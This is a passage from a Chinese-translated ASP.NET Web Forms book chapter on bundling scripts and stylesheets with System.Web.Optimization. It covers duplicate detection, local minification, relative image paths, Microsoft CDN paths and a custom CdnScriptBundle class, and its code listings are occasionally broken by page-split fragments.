        public static void RegisterBundles(BundleCollection bundles) {
            // bundles will be defined here
        }
    }
}
```

`System.Web.Optimization`命名空间包含支持捆绑包功能的类。我们将使用传递给`RegisterBundles`方法的`BundleCollection`对象来设置我们的捆绑包。不过，首先我们将添加一个全局应用程序类，它将在应用程序启动时调用`BundleConfig.RegisterBundles`方法，如清单 39-6 所示。

***清单 39-6***。`Global.asax.cs`文件的内容

```csharp
using System;
using System.Web.Optimization;

namespace ClientDev {
    public class Global : System.Web.HttpApplication {

        protected void Application_Start(object sender, EventArgs e) {
            BundleConfig.RegisterBundles(BundleTable.Bundles);
        }
    }
}
```

我们将静态`BundleTable.Bundles`属性返回的`BundleCollection`对象传递给`RegisterBundles`方法。将配置分离到其自己的类中，使得注册捆绑包的代码可以独立于应用程序的其余部分进行测试，这是我们在第 11 章中提到的主题。

#### 创建脚本捆绑包

准备工作完成后，定义捆绑包就很简单了。在清单 39-7 中，你可以看到我们如何更新了`App_Start/BundleConfig.cs`类文件，以定义示例应用程序所需的捆绑包。

***清单 39-7***。在`App_Start/BundleConfig.cs`文件中定义捆绑包

```csharp
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new ScriptBundle("~/bundle/jquery")
                    .Include("~/Scripts/jquery-{version}.js");

            Bundle jqueryui = new ScriptBundle("~/bundle/jqueryui")
                    .Include("~/Scripts/jquery-{version}.js",
                        "~/Scripts/jquery-ui-{version}.js");

            bundles.Add(jquery);
            bundles.Add(jqueryui);
        }
    }
}
```

我们定义了两个脚本捆绑包，分别命名为`jquery`和`jqueryui`。我们通过创建`ScriptBundle`对象的新实例来创建捆绑包，传入一个相对于应用程序根目录的 URL（如第 22 章所述），该 URL 将用于在 Web Form 中包含该捆绑包。惯例是在 URL 前加上`~/bundle`前缀，这样就不会混淆捆绑包和应用程序包含的其他类型的资源。

我们使用`Include`方法指定要包含在捆绑包中的 JavaScript 文件，该方法接受一个或多个文件名，这些文件名被指定为相对于应用程序根目录的 URL。



我们的`jquery`包包含 jQuery 脚本文件，而`jqueryui`包包含 jQuery 和 jQuery UI 脚本文件。请注意，在命名要添加到包中的文件时，我们没有显式指定版本名称。相反，我们使用`{version}`来表示文件名中包含版本号的部分，如下所示：

```
... Bundle jquery = new ScriptBundle("∼/bundle/jquery")
    .Include("∼/Scripts/jquery-{version}.js"); ...
```

`{version}`部分非常方便，因为它可以匹配指定文件的任何版本，在本例中它将匹配`jquery-1.8.2.js`，但也能无缝匹配`Scripts`文件夹中安装的任何其他版本的 jQuery 文件。这对于使用 NuGet 非常理想，因为它允许我们更新所使用的包，同时仍然将包中包含的文件纳入我们的包中。

### 应用脚本包

一旦我们定义了一个脚本包，就可以将其应用于需要其中包含的脚本文件的 Web Forms，并移除之前需要的显式`script`元素。您可以在清单 39-8 中看到我们是如何做到这一点的，该清单展示了我们将上一节中定义的一个脚本包应用于`Default.aspx` Web Form 的`head`元素。

***清单 39-8***. 将脚本包应用于 Default.aspx 文件的 head 元素

```
... <head runat="server">
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jqueryui") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head> ...
```

我们添加了一个代码块，调用`System.Web.Optimization.Scripts.Render`方法，并传入我们为所需脚本包定义的 URL，在本例中是`∼/bundle/jqueryui`。

![image](img/sq.jpg) **提示** 每个包都是独立的，因此我们不需要添加`jquery`包，因为 jQuery 库文件也是`jqueryui`包的一部分。

要查看包的效果，请启动应用程序并查看浏览器为`Default.aspx` Web Form 显示的 HTML 源代码。`head`部分将包含一组`script`元素，这些元素引用了我们添加到包中的 JavaScript 文件，如下所示：

```
... <head>
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <script src="/Scripts/jquery-1.8.2.js"></script>
    <script src="/Scripts/jquery-ui-1.10.2.js"></script>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head> ...
```

我们已经用单个包替换了显式的`script`元素，该包会自动包含我们指定的 JavaScript 文件的最新版本。这意味着当我们升级 JavaScript 包时，不再需要更新单个 Web Form 的文件引用。

### 避免包文件重复

当您将多个包应用于一个 Web Form 时，有可能同一个 JavaScript 文件会被多个包引用。一个常见的错误是使用多个代码块来导入包，导致公共文件重复。为了演示这个问题，我们在`Default.aspx` Web Form 中添加了第二个包，如清单 39-9 所示。

***清单 39-9***. 在 Default.aspx 文件中添加第二个包

```
... <head runat="server">
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jqueryui") %>
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jquery") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head> ...
```

我们添加了之前定义的`jquery`包，这意味着我们添加到`Default.aspx`文件中的两个包都包含了`Scripts/jquery-1.8.2.js`文件。这会导致一个问题，您可以在启动应用程序并请求该 Web Form 时看到。我们在发送给浏览器的 HTML 中为同一个文件创建了两个`script`元素，如下所示：

```
... <head>
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <script src="/Scripts/jquery-1.8.2.js"></script>
    <script src="/Scripts/jquery-ui-1.10.2.js"></script>
    <script src="/Scripts/jquery-1.8.2.js"></script>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head> ...
```

大多数浏览器足够智能，不会重复请求同一个文件，但第二个`script`元素导致的问题是，jQuery 定义的全局变量和函数在 jQuery UI 加载后被重新初始化。不深入探讨 JavaScript 库的工作原理，这个第二个`script`元素会破坏 jQuery UI，并产生错误（或者根据浏览器的不同，只会导致 jQuery UI 静默失败，而不会将 HTML 中的`input`元素转换为按钮小部件）。向 Web Form 添加多个包的正确方法是将包 URL 传递给`Scripts.Render`方法的单次调用，如清单 39-10 所示。

***清单 39-10***. 在 Default.aspx 文件中无重复地添加多个包

```
... <head runat="server">
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jquery", "∼/bundle/jqueryui") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head> ...
```

`Render`方法接受多个包 URL，并且它会合并每个包中引用的文件集，以确保没有重复。

![image](img/sq.jpg) **警告** 当启用包优化时，重复文件的检测和移除功能不起作用。我们将在本章后面介绍包优化。

### 创建样式包

包也可以用于 CSS 样式表。处理样式表不像处理 JavaScript 那样复杂或容易出问题。我们面临的主要问题是需要确保正确的样式表被应用到 Web Form。随着项目使用的样式变得越来越复杂，并跨越越来越多的文件，保持 Web Forms 中`link`元素最新所需的工作量变得繁重——而且很容易遗漏一个文件或输错文件名。在清单 39-11 中，您可以看到我们如何向应用程序添加了一个样式包。

***清单 39-11***. 在 App_Start/BundleConfig.cs 文件中创建样式包

```
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new ScriptBundle("∼/bundle/jquery")
                    .



`Include("∼/Scripts/jquery-{version}.js");`  
`Bundle jqueryui = new ScriptBundle("∼/bundle/jqueryui")`  
`.Include("∼/Scripts/jquery-{version}.js", "∼/Scripts/jquery-ui-{version}.js");`  
`Bundle basicStyles = new StyleBundle("∼/bundle/basicCSS")`  
`.Include("∼/MainStyles.css", "∼/ErrorStyles.css");`  
`Bundle jqueryUIStyles = new StyleBundle("∼/bundle/jqueryUICSS")`  
`.IncludeDirectory("∼/Content/themes/base", "*.css");`  
`bundles.Add(jquery);`  
`bundles.Add(jqueryui);`  
`bundles.Add(basicStyles);`  
`bundles.Add(jqueryUIStyles);`  

我们定义了两个脚本包——第一个包含本章开头创建的样式表，另一个包含 jQuery UI 包附带的 CSS 文件。我们使用了 `IncludeDirectory` 方法来包含 `Content/themes/base` 目录下的所有文件。`IncludeDirectory` 方法可用于脚本包和样式包。它接受两个参数：目录名称和一个搜索模式，用于匹配应包含的文件。（实际上，我们并不需要该目录下的所有文件来让 jQuery UI 正常工作，但我们将它们包含进来，以演示如何使用包。）在清单 39-12 中，你可以看到我们如何在 `Default.aspx` Web 窗体的 `head` 元素中应用这两个样式包。

**清单 39-12.** 将样式包添加到 Default.aspx 文件的 head 元素中

```
...
<head runat="server">
    <title></title>
    <%: System.Web.Optimization.Styles.Render("∼/bundle/basicCSS",
        "∼/bundle/jqueryUICSS") %>
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jquery", "∼/bundle/jqueryui") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head>
...
```

我们采用类似的方法将脚本包添加到 Web 窗体中，不同之处在于我们调用了 `System.Web.Optimization.Styles.Render` 方法。

![image](img/sq.jpg) **警告** 打包系统不会区分包中的文件类型，脚本包和样式包仅在于它们生成的 HTML 元素不同。因此，在向 Web 窗体添加包时，很容易用错方法。ASP.NET 不会报告错误，但某些浏览器会，并且你的 Web 窗体将无法按预期工作。

### 使用打包优化

包作为管理和维护工具非常有用，因为它们让我们免于手动更新 `script` 和 `link` 元素的繁琐工作。但它们还有另一个妙用——可以优化发送到浏览器的内容。优化包有两种方式：第一种是*本地优化*，第二种是使用*内容分发网络*（CDN）。我们将在后续章节中解释这两种方式，但在此之前，我们先更详细地了解默认的包行为。

默认情况下，每个 `script` 和 `link` 元素指定的文件内容会通过独立的网络连接单独请求。浏览器使用固定数量的并发网络请求，这就是为什么你经常需要等待脚本文件或样式表加载完成后，网站才能显示出来。浏览器对单个网站的并发请求数量有限，通常为六个。你可以通过启动应用程序，并从 Internet Explorer 设置菜单中选择 `F12 开发人员工具`（或当 IE 获得焦点时按 F12 键）来观察这一过程。

点击 `网络` 选项卡以打开 IE 网络分析器，然后点击 `清除浏览器缓存` 按钮（图标上带有红色叉号的按钮）。

点击 `开始捕获` 按钮，然后在主浏览器窗口中按 F5 键重新加载 `Default.aspx` Web 窗体。分析器将显示为呈现该 Web 窗体而获取 HTML、CSS 和 JavaScript 文件所建立的网络连接的详细信息，如图 39-2 所示。（根据开发机器的配置和性能，你可能会看到略有不同的结果。）

![9781430242543_Fig39-02.jpg](img/9781430242543_Fig39-02.jpg)

图 39-2. 分析 Default.aspx Web 窗体所需的浏览器请求

从图中可能难以看清细节，但浏览器共发出了 24 个请求，总计传输了 785,033 字节的数据。这些请求发生得很快，这是因为浏览器和应用程序运行在同一台设备上，该设备拥有大量内存且没有执行其他任务。对于通过互联网的连接，发起这些请求的开销会大得多。这 24 个请求中有许多是针对我们添加的 jQuery UI CSS 文件的，这些文件仅用于演示包的工作原理，而 Web 窗体实际上并不需要它们。然而，与真实项目相比，这个请求数量仍然算少的——在真实项目中，我们经常看到包含 100 个或更多文件的 Web 窗体，尤其是在使用内容管理模板等预打包解决方案时。

#### 使用本地优化

本地优化意味着内容会被压缩和合并，以减少请求数量。要启用本地优化，我们需要更新 `Web.config` 文件，将 `system.web/compilation` 元素上的 `debug` 标志设置为 `false`。这表示我们希望应用程序以部署时的行为方式运行。（当你使用我们在第 10 章中展示的模型部署应用程序时，此属性会自动更改。）你可以在清单 39-13 中看到我们所做的更改。

**清单 39-13.** 在 Web.config 文件中禁用调试设置

```
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <system.web>
    <compilation debug="false" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>
</configuration>
```

![image](img/sq.jpg) **提示** 更改 `debug` 属性的影响远不止启用包优化——它还会启用编译器优化，并移除 Visual Studio 调试器所需的符号。如果你希望在不进行其他更改的情况下启用包优化，可以将静态属性 `BundleTable.EnableOptimizations` 设置为 `true`。这通常在全局应用程序类中完成。

再次启动应用程序（选择不带调试器运行的选项），并重复分析浏览器请求的过程。你将能够看到优化的效果，如图 39-3 所示。

![9781430242543_Fig39-03.jpg](img/9781430242543_Fig39-03.jpg)

图 39-3. 包优化的效果

浏览器发出了 6 个请求，总计传输了 494,860 字节的数据，这显著减少了数据传输量（通过使用压缩内容实现）和网络请求数量（通过将多个文件的内容合并在一起实现）。

打包功能中用于管理脚本和样式表的部分比优化功能更健壮、设计更完善。仔细查看浏览器发出的请求会发现一些问题，我们将在后续章节中描述这些问题。

#### 修复文件重复问题

我们首先要处理的问题是，启用优化会禁用检测多个包中引用相同文件的功能。



在分析器中可以看到此效果：两个 JavaScript 文件的 URL 被请求：

```
http://localhost:63223/bundle/jquery?v=37cfAnNlsc0DRT6NbRj2m9jH9p2KI8RM1_wA0IiL9AQ1
http://localhost:63223/bundle/jqueryui?v=Fe-fsVpEKFt3H04DJcBWMZHKgQrUqzCWpQybW3Z8y_U1
```

这些 URL 引用了捆绑包的名称，并包含一个唯一的版本标识符，允许浏览器缓存内容，同时不会阻止部署新版本的捆绑包。就我们的目的而言，这意味着`jquery-1.8.2.js`文件的压缩内容被发送了两次——一次是单独发送，另一次是与 jQuery UI 文件的压缩内容拼接后发送。由于每个捆绑包通过其自己的 URL 被引用，因此内容将被下载两次。启用本地优化时，我们必须手动识别重复的引用，并创建避免重复的捆绑包。对于我们的示例，解决方案很简单，我们可以从 Web 窗体中移除`jquery`捆绑包，如清单 39-14 所示。

***清单 39-14***。从`Default.aspx`文件中移除一个捆绑包

```
...
<head runat="server">
    <title></title>
        <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jqueryui") %>
    <%: System.Web.Optimization.Styles.Render("∼/bundle/basicCSS",
        "∼/bundle/jqueryUICSS") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head>
...
```

您可以通过启动应用程序并再次分析请求来查看更改的效果，如图 39-4 所示。

![9781430242543_Fig39-04.jpg](img/9781430242543_Fig39-04.jpg)

图 39-4。从优化的捆绑包中移除重复内容

通过此更改，浏览器需要发出五个请求，总计 401,207 字节。

![image](img/sq.jpg) **警告** 重复的 JavaScript 文件除了消耗带宽外，还可能引起严重问题。JavaScript 文件的加载顺序很重要，因为 JavaScript 依赖全局变量和函数来实现库之间的依赖关系。如果存在重复文件，例如库的顺序是 jQuery、jQuery UI，然后是 jQuery，那么第二个 jQuery 文件将重置 jQuery UI 所依赖的全局变量，并导致错误。在启用本地优化时，您需要仔细测试，不要仅仅假设部署后一切都能正常工作。

### 修复相对图像问题

如果仔细查看优化请求的分析结果，您会注意到最后一个请求返回了`404`错误消息，指示请求的文件未找到。此请求针对的是 jQuery UI 用于为按钮添加视觉效果的一个图像文件。您可以通过比较启用和未启用浏览器优化时浏览器显示的按钮来看到这一点，如图 39-5 所示。这是一个细微的效果，但当图像文件不可用时，按钮会呈现单一的平面颜色。

![9781430242543_Fig39-05.jpg](img/9781430242543_Fig39-05.jpg)

图 39-5。jQuery UI 按钮图像文件不可用的效果

问题出现的原因是 jQuery UI 尝试相对于 CSS 文件的位置加载图像，而本地优化更改了用于请求捆绑包内容的 URL。以下是用于请求 jQuery UI CSS 的`link`元素：

```
<link href="/bundle/jqueryUICSS?
v=29zy8dfjUMm7L9QFkVHiw3Xo4FYYxRaIoqkW8CLZSk41"
    rel="stylesheet"/>
```

拼接后样式表的内容基于捆绑包名称，而不是文件位置。因此，当 jQuery UI 尝试使用如下 URL 请求图像文件时，将找不到匹配项：

```
http://localhost:63223/bundle/images/ui-bg_glass_75_dadada_1x400.png
```

解决此问题的最简单方法是更改我们为捆绑包创建的 URL，以便 jQuery UI 能够找到其图像文件，如清单 39-15 所示。

***清单 39-15***。在`App_Start/BundleConfig.cs`文件中更改捆绑包 URL

```
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new ScriptBundle("∼/bundle/jquery")
                    .Include("∼/Scripts/jquery-{version}.js");

            Bundle jqueryui = new ScriptBundle("∼/bundle/jqueryui")
                    .Include("∼/Scripts/jquery-{version}.js",
                        "∼/Scripts/jquery-ui-{version}.js");

            Bundle basicStyles = new StyleBundle("∼/bundle/basicCSS")
                    .Include("∼/MainStyles.css", "∼/ErrorStyles.css");

            Bundle jqueryUIStyles = new StyleBundle("∼/Content/themes/base/jqueryUICSS")
                    .IncludeDirectory("∼/Content/themes/base", "*.css");

            bundles.Add(jquery);
            bundles.Add(jqueryui);
            bundles.Add(basicStyles);
            bundles.Add(jqueryUIStyles);
        }
    }
}
```

我们必须更改捆绑包的 URL，以匹配磁盘上文件的位置。这允许相对于捆绑包 URL 发出的文件请求正常工作。在清单 39-16 中，您可以看到我们如何将新的捆绑包 URL 应用于`Default.aspx` Web 窗体。

***清单 39-16***。将新的捆绑包 URL 应用于`Default.aspx`文件

```
...
<head runat="server">
    <title></title>
    <%: System.Web.Optimization.Styles.Render("∼/bundle/basicCSS",
        "∼/Content/themes/base/jqueryUICSS") %>
     <%: System.Web.Optimization.Scripts.Render("∼/bundle/jqueryui") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head>
...
```

如果您再次运行并分析应用程序，您将看到浏览器能够找到该文件并正确显示按钮。

### 本地优化应应用到何种程度？

我们已通过使用捆绑包优化将请求数减少到五个，但我们还可以更进一步，因为其中两个请求是针对 CSS 内容的，这些内容可以合并到一个捆绑包中（从而减少为一个网络请求）。

在实际项目中，我们会在此时停止，并接受我们的 Web 窗体需要两个 CSS 样式表请求。原因是，一旦您创建了代表清晰功能块（Web 窗体的自定义 CSS、jQuery UI CSS 等）的捆绑包，您很快就会达到需要为应用程序中的每个 Web 窗体创建和维护脚本和样式捆绑包的地步。这能带来最佳的优化结果，但它重新引入了我们之前描述的管理和维护问题。

捆绑包的最佳使用方式是在易于管理和优化之间取得平衡。如果您发现每个 Web 窗体都包含一个巨大的脚本捆绑包和一个巨大的样式捆绑包，那就说明您做得过火了。

### 使用内容分发网络

一种完全不同的优化方式是使用内容分发网络（CDN），其中内容从由 Microsoft 和 Google 等公司运营的服务器加载，这些服务器托管在靠近客户端的 ISP 中。



CDN 仅托管广泛使用的 JavaScript 库，但其优势在于文件下载不会消耗你的带宽。由于许多网站使用同一套核心库（如 jQuery、jQuery UI 等），用户的浏览器可能已从其他应用缓存了这些库。即使浏览器需要下载文件，CDN 服务器也会靠近用户。对 CDN 的请求不会计入应用服务器的并发请求限制，这可以加速浏览器显示内容前所需的数据传输。在清单 39-17 中，你可以看到我们如何为 jQuery UI 包添加了对 CDN 的支持。

**清单 39-17**。在 `App_Start/BundleConfig.cs` 文件中添加对 CDN 的支持

```
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new ScriptBundle("∼/bundle/jquery");
            jquery.CdnPath = "http://ajax.aspnetcdn.com/ajax/jQuery/jquery-1.8.2.min.js";
                jquery.Include("∼/Scripts/jquery-{version}.js");

            Bundle jqueryui = new ScriptBundle("∼/bundle/jqueryui");
                jqueryui.CdnPath =
                    "http://ajax.aspnetcdn.com/ajax/jquery.ui/1.10.2/jquery-ui.min.js";
                jqueryui.Include("∼/Scripts/jquery-ui-{version}.js");

            Bundle basicStyles = new StyleBundle("∼/bundle/basicCSS")
                    .Include("∼/MainStyles.css", "∼/ErrorStyles.css");

            Bundle jqueryUIStyles = new StyleBundle("∼/Content/themes/base/jqueryUICSS")
                    .IncludeDirectory("∼/Content/themes/base", "*.css");

            bundles.UseCdn = true;

            bundles.Add(jquery);
            bundles.Add(jqueryui);
            bundles.Add(basicStyles);
            bundles.Add(jqueryUIStyles);
        }
    }
}
```

使用 CDN 时，我们必须采用不同的方法，为我们将要使用的每个 JavaScript 库定义一个包。这是因为我们需要提供一个单一的 URL 来从 CDN 获取包的内容，而 CDN 托管的是单个文件（大概是为了最大化内容被缓存的机会）。

我们使用 `CdnPath` 属性指定 CDN 的 URL。我们使用的是微软 CDN，它简单且免费。（你可以在 `http://www.asp.net/ajaxlibrary/cdn.ashx` 获取所托管库的详细信息及可用版本。）我们还需要将 `BundleCollection.UseCdn` 属性设置为 `true` 以启用 CDN 功能。在清单 39-18 中，你可以看到我们如何应用这两个脚本包来获取 jQuery 和 jQuery UI 文件。

**清单 39-18**。在 `Default.aspx` 文件中应用脚本库以配合 CDN 使用

```
...
<head runat="server">
    <title></title>
        <%: System.Web.Optimization.Styles.Render("∼/bundle/basicCSS",
        "∼/Content/themes/base/jqueryUICSS") %>
    <%: System.Web.Optimization.Scripts.Render("∼/bundle/jquery", "∼/bundle/jqueryui") %>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head>
...
```

通过这些更改，当包优化被禁用时，JavaScript 文件从 ASP.NET 服务器加载；当优化被启用时，则从我们指定的 URL 加载，如图 39-6 中的请求概况所示。

![9781430242543_Fig39-06.jpg](img/9781430242543_Fig39-06.jpg)

**图 39-6**。为 JavaScript 文件使用 CDN

浏览器发出的请求数量相同，但 jQuery 和 jQuery UI 文件来自微软 CDN。

这至少会减少运行我们应用所需的带宽。用户很可能会获得更好的体验，因为内容将来自其 ISP 本地的服务器。

![image](img/sq.jpg) **提示** 我们可以在单个 Web Form 中混合搭配 CDN 和本地优化的包。在此示例中，我们的 JavaScript 文件来自 CDN，但样式包仍然来自我们的 ASP.NET 服务器，并且已按照本章前面所述进行了合并和压缩。

CDN 可能很有用，但它们削弱了包提供的一些管理优势。没有机制可以将本地使用的 JavaScript 库版本与从 CDN 获取的版本进行匹配。这意味着当你更新 NuGet 包时，必须小心地手动更新你使用的 CDN URL，或者准备测试你所使用库的两个版本。如果你确实使用了 CDN，请确保进行彻底测试，并保持所有本地文件和远程 URL 同步。

### 确保控件可用的库

一些内置控件需要 jQuery 才能运行，包括我们在第 38 章中展示的复杂数据控件。ASP.NET 包功能不支持管理控件的脚本库需求，因此微软依赖于使用 `System.Web.UI.ScriptManager` 和 `System.Web.UI.ClientScriptManager` 类的旧方法来确保 jQuery 可用。

`ScriptManager` 和 `ClientScriptManager` 类试图确保控件不会为它们所需的文件生成重复的 `script` 元素。它们通过要求控件和 Web Form 之间事先协调以定义将要使用的文件来实现这一点，这削弱了控件带来的一些好处，并重新引入了包试图防止的管理问题。`ScriptManager` 和 `ClientScriptManager` 类尚未与包功能集成。这意味着我们需要一种方法来弥合数据控件的期望与我们应用中定义的包之间的差距。

幸运的是，数据控件在使用 `ClientScriptManager` 类检查 jQuery 时并不严格。我们可以在 `App_Start/BundleConfig.cs` 文件中添加一个简单的语句来满足控件需求，而无需支持两个独立的脚本管理功能，如清单 39-19 所示。

**清单 39-19**。在 `App_Start/BundleConfig.cs` 文件中绕过数据控件的 jQuery 检查

```
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new ScriptBundle("∼/bundle/jquery");
            jquery.CdnPath = " http://ajax.aspnetcdn.com/ajax/jQuery/jquery-1.8.2.min.js ";
                jquery.Include("∼/Scripts/jquery-{version}.js");

            Bundle jqueryui = new ScriptBundle("∼/bundle/jqueryui");
                jqueryui.CdnPath =
                    " http://ajax.aspnetcdn.com/ajax/jquery.ui/1.10.2/jquery-ui.min.js ";
                jqueryui.Include("∼/Scripts/jquery-ui-{version}.js");

            Bundle basicStyles = new StyleBundle("∼/bundle/basicCSS")
                    .Include("∼/MainStyles.css", "∼/ErrorStyles.css");

            Bundle jqueryUIStyles = new StyleBundle("∼/Content/themes/base/jqueryUICSS")
                    .IncludeDirectory("∼/Content/themes/base", "*.css");

            bundles.UseCdn = true;
            ScriptManager.ScriptResourceMapping.AddDefinition("jquery",
                new ScriptResourceDefinition { Path = "∼/Scripts/jquery-1.8.2.js" });
            bundles.Add(jquery);
            bundles.Add(jqueryui);
            bundles.Add(basicStyles);
            bundles.Add(jqueryUIStyles);
        }
    }
}
```



`Add(basicStyles);`  
`bundles.Add(jqueryUIStyles);`  
`}`  
`}`  
`}`  

此语句指定了当需要 jQuery 时，控件将添加到 HTML 中的 JavaScript 文件。`ScriptManager` 类不支持 `{version}` 功能，因此必须指定文件的完整名称。

尽管 `ScriptManager` 类尚未完全集成到捆绑功能中，但它已进行了更新，以避免为捆绑中包含的文件添加 `script` 元素。然而，我们得到的结果不一致，并且在禁用捆绑优化时它完全不起作用。请注意，避免在 HTML 中出现多个版本的 jQuery 文件。

对于自定义控件，我们建议尝试直接或通过捆绑来包含 `script` 元素。没有很好的方法来协调文件名和版本。你很快就会造成同一库的不同版本被发送到客户端的情况。相反，我们更倾向于检查该库是否已被应用该控件的 Web Form 加载，如果未加载则报告错误。此错误将在开发和测试期间被检测到，并将相应的 JavaScript 文件添加到 Web Form 使用的捆绑中。你可以在清单 39-20 中看到一个名为 `SimpleUserControl.ascx` 且需要 jQuery 的用户控件的简单示例。

**清单 39-20.** `SimpleUserControl.ascx` 文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true" 
    CodeBehind="SimpleUserControl.ascx.cs" Inherits="ClientDev.SimpleUserControl" %>

<script>
    if (jQuery) {
        $(document).ready(function () {
            $('#nameSpan').text("Simple User Control");
        });
    } else {
        throw new Error("jQuery is required");
    }
</script>

<div>
    This is the <span id="nameSpan"></span>
</div>
```

这是一个简单的控件，但你可以看到我们如何检查是否定义了一个名为 `jQuery` 的函数。这是 jQuery 库已下载并初始化的信号。每个流行的 JavaScript 库都有类似的测试可供执行。

### 综合运用

为了结束本章，我们将向你展示如何创建一个自定义脚本捆绑，该捆绑支持 CDN URL 以及本地 `script` 文件的 `{version}` 字符串。在清单 39-21 中，你可以看到我们创建的名为 `CdnScriptBundle.cs` 的类文件的内容。

**清单 39-21.** `CdnScriptBundle.cs` 文件的内容

```
using System.Linq;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Optimization;

namespace ClientDev {
    public class CdnScriptBundle : ScriptBundle {

        public CdnScriptBundle(string path)
            : base(path) {
        }

        public Bundle CdnInclude(string filePath, string cdnPath) {
            Bundle result = base.Include(filePath);

            BundleContext ctx = new BundleContext(
                new HttpContextWrapper(HttpContext.Current),
                BundleTable.Bundles,Path);

            Regex regexp = new Regex(@"(\d+(?:\.\d+){1,3})", RegexOptions.IgnoreCase);
            string version = regexp.Match(EnumerateFiles(ctx).First().Name).Value;
            CdnPath = cdnPath.Replace("{version}", version);
            return result;
        }
    }
}
```

在我们撰写本文时，`System.Web.Optimization` 程序集的源代码尚未由微软发布，但微软已承诺很快会发布（尽管这个承诺已经有一段时间未兑现了）。我们使用反编译器来弄清楚捆绑功能的工作原理（我们喜欢 Red Gate 的 .NET Reflector，但也有其他同样好用的工具），并创建了一个派生自 `ScriptBundle` 的类。

`ScriptBundle` 类及其派生自的 `Bundle` 类并非为可扩展性而编写，因此我们必须进行一些调整才能获得所需的行为。我们定义了一个 `CdnInclude` 方法，让基类处理 `{version}` 字符串并匹配物理文件，我们用它来提取版本号并将其插入到也传递给 `CdnInclude` 方法的 CDN URL 中。你可以在清单 39-22 中看到我们如何将这个新的捆绑类应用到 `BundleConfig.cs` 文件中。

**清单 39-22.** 将自定义捆绑类应用到 `App_Start/BundleConfig.cs` 文件

```
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

//namespace ClientDev.App_Start {
namespace ClientDev {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {

            Bundle jquery = new CdnScriptBundle("~/bundle/jquery")
                .CdnInclude("~/Scripts/jquery-{version}.js",
                    "http://ajax.aspnetcdn.com/ajax/jQuery/jquery-{version}.min.js");

            Bundle jqueryui = new ScriptBundle("~/bundle/jqueryui");
                jqueryui.CdnPath =
                    " http://ajax.aspnetcdn.com/ajax/jquery.ui/1.10.2/jquery-ui.min.js ";
                jqueryui.Include("~/Scripts/jquery-ui-{version}.js");

            Bundle basicStyles = new StyleBundle("~/bundle/basicCSS")
                    .Include("~/MainStyles.css", "~/ErrorStyles.css");

            Bundle jqueryUIStyles = new StyleBundle("~/Content/themes/base/jqueryUICSS")
                    .IncludeDirectory("~/Content/themes/base", "*.css");

            bundles.UseCdn = true;

            ScriptManager.ScriptResourceMapping.AddDefinition("jquery",
                new ScriptResourceDefinition { Path = "~/bundles/jquery" });
            bundles.Add(jquery);
            bundles.Add(jqueryui);
            bundles.Add(basicStyles);
            bundles.Add(jqueryUIStyles);
        }
    }
}
```

我们将本地文件定义为 `~/Scripts/jquery-{version}.js`，它将匹配 `jquery-1.8.2.js` 文件。然后将此文件的版本号应用于 URL 参数，以便 CDN 将使用 `http://ajax.aspnetcdn.com/ajax/jQuery/jquery-1.8.2.min.js` 进行查询，从而使 jQuery 库的本地版本和 CDN 版本保持同步。

